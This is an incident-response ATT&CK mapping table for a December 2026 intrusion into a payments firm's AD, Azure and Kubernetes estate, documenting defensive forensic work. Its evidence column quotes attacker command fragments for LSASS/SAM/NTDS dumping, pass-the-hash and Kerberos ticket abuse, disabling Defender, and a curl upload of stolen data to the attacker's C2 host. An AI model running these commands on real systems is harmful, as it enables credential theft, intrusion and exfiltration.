# Consolidated TTP List — AIR-DS-2026-001 (ARTEX / Mizan Chain)

All tactics, techniques and sub-techniques the actor was **observed to use** (or attempt) during the
2026-12-06T18:46Z → 12-07T00:05Z intrusion, consolidated into a **single table**. Rows are ordered by
the attack's progression (tactic then technique). This list merges the canonical mapping in
[`attack_mapping.md`](attack_mapping.md) and `IR_Report.md` §8 with the additional observed
techniques recorded in the network (`NF-`), memory (`MF-`) and disk (`DF-`) forensics phases, the
cross-source correlation matrix (`C-`), and the raw attacker command evidence in `evidence/`
(Sysmon / PowerShell-4104 / auditd / IIS extracts).

**Confidence legend:** `[obs]` directly observed · `[corr]` corroborated by ≥2 sources ·
`[att]` attempted / failed or outcome unconfirmed · `[infer]` inference / tooling presence only ·
`[neg]` negative evidence (colour only — not attacker use).

> Credential, key and token **values are never reproduced** — only their use and location.

| Tactic | Technique | ATT&CK ID | Observed detail & evidence |
|---|---|---|---|
| Reconnaissance | Active Scanning | T1595 | 84,668 requests to `/admin/Default.aspx` via the App Gateway; kubelet `10250` port sweep and `/dev/tcp` checks from lnx01 (`NF-01`, `NF-04`; F1/F3). `[obs]` |
| Reconnaissance | Acquire Infrastructure: Virtual Private Server | T1583.003 | C2 hosted on public VPS `37.27.52.19` = `artex.agenticir.si`, with a linked Tailscale node `artex.tail8bbedf.ts.net` (`NF-12`; C-04). `[obs]` |
| Resource Development | Stage Capabilities | T1608 | Built and pushed a poisoned production image (registry tag re-point of `mizan/settlement-engine:1.4.0`) to stage the credential-stealing implant (`DF-32`; F22). `[obs]` |
| Initial Access | Exploit Public-Facing Application | T1190 | SQLi in `Track.aspx?ref=` (MizanPay portal); PostgreSQL `COPY … FROM PROGRAM` RCE on lnx01; KYC upload `.jpg`/`.ASHX` extension-filter bypass (`NF-01`, `NF-03`; `DF-25`, `DF-26`; F1/F3/F23). `[corr]` |
| Initial Access | Valid Accounts | T1078 | Use of legitimate accounts `svc_settle`, `adm.r.cruz`, `helpdesk.temp`, `svc_deploy` and service principal `MizanPay-Deploy` (F4/F7). `[corr]` |
| Initial Access / Priv-Esc | Valid Accounts: Domain Accounts | T1078.002 | `adm.r.cruz` used for PKINIT / pass-the-ticket; DCSync executed as SYSTEM on dc01 (F4; `DF-42`, `DF-47`). `[corr]` |
| Initial Access / Priv-Esc | Valid Accounts: Cloud Accounts | T1078.004 | `helpdesk.temp` (password harvested from AD `Description`) logged in from `37.27.52.19`; `adm.r.cruz` used for Entra escalation (F25; `DF-51`, `DF-53`). `[corr]` |
| Initial Access | Brute Force: Password Guessing | T1110.001 | 21,169 of 21,170 `POST /api/login` calls returned 401; `/admin/Default.aspx` returned 200 21,167× (`NF-15`). `[obs]` |
| Initial Access | Brute Force: Password Spraying | T1110.003 | Spray from `37.27.52.19` (`curl/7.88.1`, `Python-urllib/3.12`) across `e.costa`, `adm.r.cruz`, `cloudadmin`, `helpdesk.temp`, `r.cruz` (F25). `[obs]` |
| Initial Access | Brute Force: Credential Stuffing | T1110.004 | Same spray wave — `e.costa` 99×`50126` then `50053` account lockout (F25). `[obs]` |
| Execution | Command and Scripting Interpreter: PowerShell | T1059.001 | RunCommand `scriptNN.ps1` executed as `MIZAN\SYSTEM` fleet-wide; ca01/dc01/fs01 operator playbooks (`DF-43`, `DF-47`, `DF-51`; F5/F12). `[corr]` |
| Execution | Command and Scripting Interpreter: Unix Shell | T1059.004 | `sh /tmp/pl.sh`, `bash -c`, and `COPY … FROM PROGRAM 'sh -c "…"'` on lnx01 (`DF-01`, `DF-02`; F3). `[obs]` |
| Execution | Command and Scripting Interpreter: Windows Command Shell | T1059.003 | Web-shell `cmd /c` and `pth.bat` (`DF-20`; F2). `[obs]` |
| Execution | Command and Scripting Interpreter: Visual Basic | T1059.005 | VBS/payload strings resident in host memory on CA/workstation hosts — tooling presence, not proven local execution (`MF-17`). `[infer]` |
| Execution | Native API | T1106 | RunCommand/payload execution via native APIs; process tree `RunCommandExte → cmd → powershell` (`MF-14b`, `MF-22`). `[infer]` |
| Execution | Windows Management Instrumentation | T1047 | Web-shell/RunCommand WMI abuse: `wmic os get Caption,Version,OSArchitecture`, `wmic service get name,pathname,startname,state`, `([wmiclass]'Win32_Process').Create($c)` and `([wmiclass]'Win32_ShadowCopy').Create(...)` (web01/dc01/ws02; F2/F5; `DF-21`, `DF-46`). `[obs]` |
| Execution | Cloud Administration Command | T1651 | Azure VM **Run Command** — 1,646 operations by SP `MizanPay-Deploy`; 690 recovered script bodies (`DF-43`, `DF-46`, `DF-51`; F5/F12/F24). `[corr]` |
| Execution | Container Administration Command | T1609 | Kubelet `/run/…?cmd=` exec into pods on k8s02 (`DF-03`; F3). `[obs]` |
| Execution | Scheduled Task/Job: Scheduled Task | T1053.005 | ws01 `\IT\*` tasks (`Patch Saturday reminder`, `Disk space report`, `GPO report`) — **resolved benign** (`r.cruz` automation) (F6). `[neg]` |
| Persistence | Account Manipulation: Additional Cloud Roles | T1098.003 | `Helpdesk Temp` and `Renzon Cruz (admin)` added to **Global Administrator** outside PIM (F7/F25). `[corr]` |
| Persistence | Account Manipulation: Additional Cloud Credentials | T1098.001 | Credential `pentest-i251` added to `SIM-Vendor` app; new Entra app secret minted 23:24:43Z (2-year lifetime) on fs01 (`DF-53`; F25). `[corr]` |
| Persistence | Create Account: Cloud Account | T1136.003 | Backdoor application + service principal `pentest-i200-test` created by `helpdesk.temp` (F7/F25). `[corr]` |
| Persistence | Server Software Component: Web Shell | T1505.003 | ASPX/ASHX shells (`f/put/sh/srv/e/r/g/s/y.ASHX`) in `uploads/kyc/CUS-777777/`; host-resident HTTP backdoor `/tmp/up.py:9911` on lnx01 (`NF-02`, `DF-10`, `DF-20`; F1/F2). `[corr]` |
| Persistence / Priv-Esc | Deploy Container | T1610 | Rogue pod `pentest-hijack-check` created in the `payments` namespace via the stolen cluster token (probe/recon), then deleted (`DF-06`, `DF-16`, `DF-32`; `NF-06`, `NF-10`; F22). `[corr]` |
| Persistence | Implant Internal Image | T1525 | Poisoned `settlement-engine:1.4.0` replacing `app/settle.py` with `HIJACK-MARKER` v1/v2 (steals `/keys/*`, env, SA token) (`DF-28`, `DF-32`, `DF-33`; F22). `[corr]` |
| Persistence | Supply Chain Compromise: Software Supply Chain | T1195.002 | Same registry tag re-point of the production payments image; 4 poisoned pushes 23:02–23:37Z re-pulled by node containerd (`DF-32`; F22). `[corr]` |
| Persistence / Defense Evasion | Modify Authentication Process | T1556 | AD CS template abuse (ESC1 `MizanVPNUser`) + PKINIT certificate logon (`DF-47`; F4). `[corr]` |
| Persistence / Defense Evasion | Modify Authentication Process: Hybrid Identity | T1556.007 | AAD Connect Provisioning Agent (gMSA `pGMSA_59e1fd0b$`) controlled + `AZUREADSSOACC$`/`AADInternals` probed on dc01 (`DF-49`, `DF-53`). `[corr/att]` |
| Persistence / Priv-Esc | Steal or Forge Authentication Certificates | T1649 | AD CS **ESC1** cert for `CN=adm.r.cruz` (CA requests #11/#12) → PKINIT TGT (`NF-07`, `DF-44`, `DF-47`; F4/F18/F20). `[corr]` |
| Privilege Escalation | Exploitation for Privilege Escalation | T1068 | PostgreSQL `COPY FROM PROGRAM` → `postgres`; GodPotato (`gp.exe`)/JuicyPotato (`jp.exe`)/EfsPotato/SpoofPrnt (`ps.exe`) on web01 (F3/F13). `[corr]` |
| Privilege Escalation | Subvert Trust Controls: Install Root Certificate | T1553.004 | ESC1 certificate imported to enable PKINIT certificate logon (`DF-47`). `[obs]` |
| Privilege Escalation | Steal or Forge Kerberos Tickets: Golden Ticket | T1558.001 | `krbtgt` keys obtained via **local DCSync** on dc01 → golden-ticket capability (`DF-42`, `DF-48`). `[corr]` |
| Defense Evasion | Impair Defenses: Disable or Modify Tools | T1562.001 | `Add-MpPreference -ExclusionPath 'C:\Temp'` / `-ExclusionProcess mk*.exe`; ASR left in **AUDIT**; MPLog shows `mk.exe` detected but not blocked (F12/F13/F17). `[corr]` |
| Defense Evasion | Masquerading | T1036 | Tools renamed `mk.exe`→`mk2.exe`→`mkx.exe`/`mk_cp0.exe`; IT-task names on ws01 (F12). `[obs]` |
| Defense Evasion | Indicator Removal | T1070 | Probe pod `pentest-hijack-check` repeatedly created/deleted; RunCommand extension state deleted/empty; operator markers (`DF-06`; F22/F24). `[corr]` |
| Defense Evasion | Obfuscated Files or Information | T1027 | base64-encoded `pth.bat`; `mk2`/`mkx` and C# `MiniDumpWriteDump` recompiles to evade AV (F12). `[obs]` |
| Defense Evasion | Hide Artifacts: Hidden Window | T1564.003 | `powershell -nop -w hidden` strings resident in host memory (`MF-17`) — suspected. `[infer]` |
| Defense Evasion | File and Directory Permissions Modification | T1222 | `icacls C:\Temp\artx /grant 'Everyone:(OI)(CI)(RX)'` + `net share artx=C:\Temp\artx /grant:Everyone,READ` on dc01; `chmod 755 /tmp/hj/app` on lnx01 (`DF-33`, `DF-46`; F5/F22). `[corr]` |
| Defense Evasion | System Binary Proxy Execution: Rundll32 | T1218.011 | `rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <lsass-pid> …` used to dump LSASS on dc01/web01/ws02 (F5; `DF-46`; [MDE: *Suspicious access to LSASS service*]). `[obs]` |
| Defense Evasion | Deobfuscate/Decode Files or Information | T1140 | `base64 -d /tmp/ld.b64` → `/tmp/ld.py` on lnx01; PowerShell `-EncodedCommand` decoded at runtime; base64 `pth.bat` (F2/F12; `DF-08`, `DF-20`). `[obs]` |
| Credential Access | OS Credential Dumping: LSASS Memory | T1003.001 | `comsvcs.dll MiniDump` / `MiniDumpWriteDump` on dc01/web01/ws02; `lsass.dmp` 181,334,899 B (`DF-46`; F2/F5/F15). `[corr]` |
| Credential Access | OS Credential Dumping: SAM | T1003.002 | `reg save hklm\sam` / `esentutl /y /vss …\config\SAM` (`DF-46`; F5/F15). `[corr]` |
| Credential Access | OS Credential Dumping: NTDS | T1003.003 | `ntdsutil ifm create full`; `ntds.dit` **100,663,296 B** exfiltrated via web shell (`NF-08`, `DF-46`; F5/F8). `[corr]` |
| Credential Access | OS Credential Dumping: LSA Secrets | T1003.004 | `reg save hklm\security` (`DF-46`; F5). `[obs]` |
| Credential Access | OS Credential Dumping: Cached Domain Credentials | T1003.005 | `mk.exe lsadump::cache` on ws02 (F5). `[obs]` |
| Credential Access | OS Credential Dumping: DCSync | T1003.006 | 4662 replication; **remote** attempts failed (RPC 1825) but **local SYSTEM DCSync on dc01 succeeded** for `krbtgt` + `adm.r.cruz` (`DF-48`; F4/F20; D-09). `[corr]` |
| Credential Access | Unsecured Credentials: Credentials In Files | T1552.001 | `findstr "MizanPay-Deploy"` in configs; world-readable kubeconfig read (mode 0644); `helpdesk.temp` password in cleartext in AD `Description` (`DF-04`, `DF-11`; F3/F5/F11). `[corr]` |
| Credential Access | Unsecured Credentials: Private Keys | T1552.004 | `settlement-ad` key read via `cat /keys/*`; PFX `ad4.pfx`; bank SFTP + payment-signing keys (`DF-05`; F3/F4). `[corr]` |
| Credential Access | Unsecured Credentials: Cloud Instance Metadata API | T1552.005 | IMDS token retrieval from cloud VMs; SA-token/IMDS abuse (`DF-27`, `DF-28`; F3/F5). `[obs]` |
| Credential Access | Unsecured Credentials: Container API | T1552.007 | Kubelet `/run` exec; `cat /var/run/secrets/kubernetes.io/serviceaccount/token`; cluster secret dumps (`DF-03`, `DF-05`; F3). `[corr]` |
| Credential Access | Steal Application Access Token | T1528 | Deployment kubeconfig `deployer-token`; SP secret; IMDS token; app token minted from the added credential (`DF-53`; F3/F5). `[corr]` |
| Credential Access | Steal or Forge Kerberos Tickets | T1558 | `Rubeus asktgt/asktgs`, PKINIT TGT; `adm.kirbi` imported as SYSTEM (`DF-41`, `DF-42`; F4/F20). `[corr]` |
| Credential Access | Steal or Forge Kerberos Tickets: Kerberoasting | T1558.003 | `Rubeus kerberoast` (F4). `[obs]` |
| Credential Access | Steal or Forge Kerberos Tickets: AS-REP Roasting | T1558.004 | `Rubeus asreproast` (F4). `[obs]` |
| Credential Access | Credentials from Web Browsers | T1555.003 | Edge `Login Data`/`Cookies`/`Web Data` copied from ws02/ws03/ws05–07 and uploaded via `put.ASHX` (F14; C-25). `[corr]` |
| Credential Access | Credentials from Password Stores | T1555.004 | `AppData\{Local,Roaming}\Microsoft\Credentials`, `Vault`, and DPAPI `Microsoft\Protect\<SID>` master keys copied (F14). `[obs]` |
| Credential Access | Steal Web Session Cookie | T1539 | Edge `Cookies` exfiltrated (F14). `[obs]` |
| Discovery | Account Discovery: Domain Account | T1087.002 | `/tmp/ld.py` LDAP queries; Defender `IdentityQueryEvents` (`AllObjects/AllComputers/AllAccounts/AllGroups/AllUsers`) vs dc01 (`NF-05`, `DF-08`; F3/F25). `[corr]` |
| Discovery | Account Discovery: Cloud Account | T1087.004 | Graph `/users/delta()`, `/directoryRoles` + members (`DF-54`; F25/F27). `[obs]` |
| Discovery | Permission Groups Discovery: Domain Groups | T1069.002 | `ld.py` group queries (Domain Admins, Enterprise Admins, …) (F3). `[obs]` |
| Discovery | Permission Groups Discovery: Local Groups | T1069.001 | `net localgroup Administrators` from the web shell (`sh.ASHX`); `whoami /groups` (web01; F2; `DF-20`). `[obs]` |
| Discovery | File and Directory Discovery | T1083 | `find /opt/mizan-deploy`, `findstr`, `ls -la /keys`; pod route traversal probes (`DF-29`, `DF-52`; F3). `[corr]` |
| Discovery | Remote System Discovery | T1018 | `getent hosts`, `nc -z` to dc01/k8s nodes (`NF-05`, `DF-08`; F3). `[obs]` |
| Discovery | Network Service Discovery | T1046 | `hs.sh` `/dev/tcp` scanner; lnx01 port sweep of `10.10.3.0/24` incl. kubelet `10250` (`NF-04`, `DF-09`). `[obs]` |
| Discovery | Domain Trust Discovery | T1482 | `ld.py` `trustedDomain` filter; `nltest` DCLOOKUP (`NF-05`, `DF-43`, `DF-49`). `[obs]` |
| Discovery | Container and Resource Discovery | T1613 | `kubectl get ns/pods/nodes -o wide`, `auth can-i --list`; kubelet `/pods` polling (`NF-04`, `NF-10`, `DF-03`; F3). `[corr]` |
| Discovery | Cloud Service Discovery | T1526 | 4,377 `GET /servicePrincipals`, `/applications`, `roleManagement/…/estimateAccess`, `appRoleAssignedTo` (`DF-54`; F25/F27). `[obs]` |
| Discovery | System Owner/User Discovery | T1033 | `whoami`, `whoami /groups` (F2). `[obs]` |
| Discovery | System Information Discovery | T1082 | `systeminfo` (piped to `findstr /B` for `OS Name`/`OS Version`) and `wmic os get Caption,Version,OSArchitecture` via the web shell (web01; F2; `DF-20`). `[obs]` |
| Discovery | System Service Discovery | T1007 | `sc query spooler`, `sc \\dc01 query type= service state= active`, `wmic service get name,pathname,startname,state`, `Get-Service adfssrv,AzureADConnect*,ADSync*` (web01/dc01/fs01; F2/F12; `DF-43`). `[obs]` |
| Discovery | Process Discovery | T1057 | `tasklist` (piped to `findstr /i mimi`), `tasklist /fi "imagename eq lsass.exe"`, `(Get-Process lsass).Id` (web01/dc01/ws02; F5; `DF-46`). `[obs]` |
| Discovery | System Network Configuration Discovery | T1016 | `ifconfig.me/ip` external-IP check via egress proxy (`DF-38`). `[obs]` |
| Discovery | Network Share Discovery | T1135 | `net view \\10.10.1.15` → fs01 `Finance/HR/IT/Projects/Treasury`; `net share artx` creation (`DF-43`, `DF-46`, `DF-56`). `[corr]` |
| Lateral Movement | Remote Services: RDP | T1021.001 | Interactive side-session ws01→fs01 as `MIZAN\adm.r.cruz` (`Security.evtx` 4624 `LogonType=10`) 20:39:17Z (`DF-56`, `MF-22`; C-35). `[corr]` |
| Lateral Movement | Remote Services: SMB/Windows Admin Shares | T1021.002 | `net use \\web01\C$`, `net use R: \\10.10.1.10\artx`, `sc \\dc01 query`; attacker-created share `artx` (Everyone,READ) (`DF-46`; F2/F6). `[corr]` |
| Lateral Movement | Remote Services: Windows Remote Management | T1021.006 | dc01 Amcache `wsmprovhost.exe` 2026-12-07T00:00:19 + Prefetch `WSMPROVHOST` (F15). `[obs]` |
| Lateral Movement | Remote Services (LDAP/WinRM/WMI) | T1021 | `ld.py` binds to dc01:636; WinRM/WMI streams; `Invoke-Command` (F3/F15). `[obs]` |
| Lateral Movement | Use Alternate Authentication Material: Pass the Hash | T1550.002 | `sekurlsa::pth /user:adm.r.cruz /ntlm:05ad5572…` (F5). `[obs]` |
| Lateral Movement | Use Alternate Authentication Material: Pass the Ticket | T1550.003 | `Rubeus ptt /ticket:adm.kirbi` on ca01/dc01, ending in a live `adm.r.cruz` TGT (`DF-42`, `DF-47`; F4/F20). `[corr]` |
| Lateral Movement | Use Alternate Authentication Material | T1550 | Kubeconfig client-cert/`k.haddad` material staged and used (k8s API connect **failed** `code=000`) (`DF-55`). `[att]` |
| Lateral Movement | Lateral Tool Transfer | T1570 | Remote tool-transfer / “Remote exfiltration activity” MDE detections on web01/lnx01 (F13). `[obs]` |
| Collection | Data from Local System | T1005 | NTDS.dit/IFM, SAM/SECURITY/SYSTEM, `lsass.dmp`, NTUSER/browser/RDP cache artifacts (`DF-46`; F5/F8). `[corr]` |
| Collection | Data from Information Repositories | T1213 | k8s payment secrets; LDAP directory dump `/tmp/artx_all.txt` (`DF-05`; F3). `[corr]` |
| Collection | Data from Information Repositories: SharePoint/Email | T1213.002 | SharePoint/OneDrive sites + drives enumerated and **CEO mailbox hunt** via Graph token (`DF-54`; F12/F26). `[obs]` |
| Collection | Automated Collection | T1119 | `base64 -w0 sec/*.txt` loop over all secrets on lnx01; automated Graph enumeration loop (`DF-54`; F3). `[corr]` |
| Collection | Data Staged: Local Data Staging | T1074.001 | `sec/*.b64`, `C:\Temp\artx`, `C:\Temp\loot\ws02`, `C:\CorpData`, `C:\Temp\artex_stage`, `C:\Temp\i267` (`DF-52`; F3/F16). `[corr]` |
| Collection | Archive Collected Data | T1560 | `Compress-Archive` of `kyc`/`exports` + `C:\CorpData\*` + `mizanpay-config-backup-20251205.zip` into `C:\Temp\artex_stage` (F8/F12). `[obs]` |
| Collection | Archive Collected Data: Archive via Utility | T1560.001 | `loot.zip` (2,462,555 B) built on fs01; `tar`+`base64`+`split` archive on lnx01 (`DF-02`, `DF-52`). `[corr]` |
| Collection | Data from Network Shared Drive | T1039 | Treasury/Finance/HR/IT/Projects shares harvested from fs01 (`DF-52`). `[corr]` |
| Collection | Data from Cloud Storage Object | T1530 | Six backup blobs pulled from `stmizanbackups` `nightly/` via SAS token (F26). `[obs]` |
| Collection | Email Collection | T1114 | **Not observed** — no mailbox forwarding / inbox rule (`m365-exchange/mailboxes.json` all `ForwardingSmtpAddress=null`) (F26). `[neg]` |
| Command & Control | Application Layer Protocol: Web Protocols | T1071.001 | HTTPS to `artex.agenticir.si` (37.27.52.19) from lnx01/k8s02/web01; `curl POST …/api/workspace/upload?path=…/exfil` (`NF-06`, `DF-38`; F8/F12). `[corr]` |
| Command & Control | Ingress Tool Transfer | T1105 | `curl -o C:\artx\pp.jpg`; download of `mk*.exe`/`Rubeus.exe`/`Certify.exe` from `…/CUS-777777/`; `lib.tgz` fetch (`NF-06`, `DF-41`; F1/F12). `[corr]` |
| Command & Control | Non-Application Layer Protocol | T1095 | Kubelet API `10250` exec channel (F3; `NF-10`). `[obs]` |
| Command & Control | Web Service | T1102 | Web shell (`f/put/sh.ASHX`) used as the C2/command channel (F1). `[obs]` |
| Command & Control | Proxy | T1090 | Odd-port C2/proxy probing (3128=squid, 8118=privoxy) to `37.27.52.19`; egress-proxy abuse (`NF-13`, `DF-37`, `DF-38`). `[att]` |
| Command & Control | Non-Standard Port | T1571 | Repeated unanswered SYNs to C2 on non-standard ports (8800/8899/8787/8788); SNI C2 (`NF-13`, `DF-38`). `[att]` |
| Exfiltration | Exfiltration Over C2 Channel | T1041 | ~179 MiB served at the AppGW/IIS edge (141.6 MiB on the wire); NTDS.dit 100 MB via `f.ASHX` (`NF-08`, `NF-09`, `DF-46`; F8). `[corr]` |
| Exfiltration | Exfiltration Over Alternative Protocol | T1048 | MDE “Remote exfiltration activity” detections on lnx01 (detection naming) (F13). `[obs]` |
| Exfiltration | Exfiltration Over Web Service | T1567 | Staged k8s secrets + browser/DPAPI loot via `put.ASHX`; C2 upload API (`script3`) (F8/F14). `[corr]` |
| Exfiltration | Exfiltration Over Web Service: Exfiltration to Cloud Storage | T1567.002 | SAS-based `GetBlob` pull of six backups to attacker control (F26). `[obs]` |
| Exfiltration | Automated Exfiltration | T1020 | `p.sh` DB dump → `tar`+`base64` → 18,000-byte split parts for automated staging (`DF-02`). `[obs]` |
| Impact | Data Manipulation: Stored Data Manipulation | T1565.001 | SQLi `UPDATE admin_users SET role='admin'`; `DELETE FROM artex_out` (F1/F23). `[obs]` |
| Impact | Account Access Removal | — | **Not observed** — no 4720/4728/4732/4756; no DC log-clear `1102` (F1; `DF-56`). `[neg]` |

---

## Notes

- **Techniques explicitly *not* observed as attacker tradecraft** (recorded to bound the intrusion and
  avoid over-claiming): **T1543.003** (Windows Service), **T1053** / **T1547.001** (Scheduled Task,
  Registry Run Keys) boot persistence, **T1569** (System Services execution), **T1114** (Email
  Collection), and **Account Access Removal** (—). No attacker-created service, scheduled task, Run
  key, WMI subscription or SSH key was found on any of the 11 triaged hosts; the durable footholds
  were cloud-side (Entra GA/app credentials) and in-cluster (poisoned image). See
  `disk_forensics/persistence_analysis.md` and `findings.md` F19.
- **Attempted / failed** rows (`[att]`): remote DCSync (failed RPC 1825 — local DCSync succeeded),
  hybrid-identity `AADInternals` probe on dc01 (outcome unconfirmed; succeeded on fs01), the fs01
  Kubernetes API pivot (`code=000`), and odd-port C2/tunnel probing (all `S0`, no session).
- **Inference-only** rows (`[infer]`): T1059.005 and T1564.003 are based on memory-resident strings
  (tooling presence), and T1106 on process-tree evidence rather than a direct native-API observation.
- **Tactic overlaps:** several techniques are listed once under their primary tactic (e.g. T1078.002
  under Initial Access; T1550.002/.003 under Lateral Movement; T1556 under Persistence) even though
  ATT&CK maps them to multiple tactics.
- **Re-review additions (v1.1):** a second pass over the reports, the forensics findings and the raw
  command evidence recovered techniques that the first consolidation had missed — **T1610** (Deploy
  Container — present in `attack_mapping.md`/`IR_Report.md` §8.2 but omitted here), plus **T1047**
  (WMI), **T1057** (Process Discovery), **T1007** (System Service Discovery), **T1082** (System
  Information Discovery), **T1069.001** (Local Groups), **T1222** (File/Directory Permissions
  Modification), **T1218.011** (Rundll32 proxy execution) and **T1140** (Deobfuscate/Decode). These
  are all directly evidenced by attacker command lines (e.g. `wmic`, `tasklist`, `sc query`,
  `systeminfo`, `net localgroup`, `icacls /grant`, `rundll32 comsvcs.dll MiniDump`, `base64 -d`).
- **Mapping not adopted — T1556.006 (MFA):** `network_forensics/findings.md` (NF-07) tags the AD CS
  ESC1 chain with **T1556.006** (Modify Authentication Process: Multi-Factor Authentication). No MFA
  modification was observed; the behaviour is better covered by **T1649** + **T1556** (already
  listed), so T1556.006 is deliberately **not** included.
- **Considered but not adopted — T1490 (Inhibit System Recovery):** the RunCommand playbook creates a
  `Win32_ShadowCopy` to read SAM/SYSTEM and then deletes that same copy (`VSSDEL`). This is
  credential-access staging plus cleanup of the operator's own artefact, not destruction of the
  host's recovery data, so it is recorded under **T1003.002**/**T1070** rather than T1490.
- **Sub-technique granularity:** parent rows **T1016**, **T1027**, **T1036** and **T1070** are kept at
  the parent level; their observed sub-technique behaviours are `ifconfig.me/ip` (T1016.001),
  base64/`-EncodedCommand` obfuscation (T1027.010/T1140), tool renames to legitimate names/locations
  (T1036.005) and file/artefact deletion (T1070.004).
- **Primary sources:** [`attack_mapping.md`](attack_mapping.md) (canonical), `findings.md` (F0–F28),
  `IR_Report.md` §8, `network_forensics/`, `memory_forensics/`, `disk_forensics/` and
  `correlation/correlation.md` (C-01…C-35).
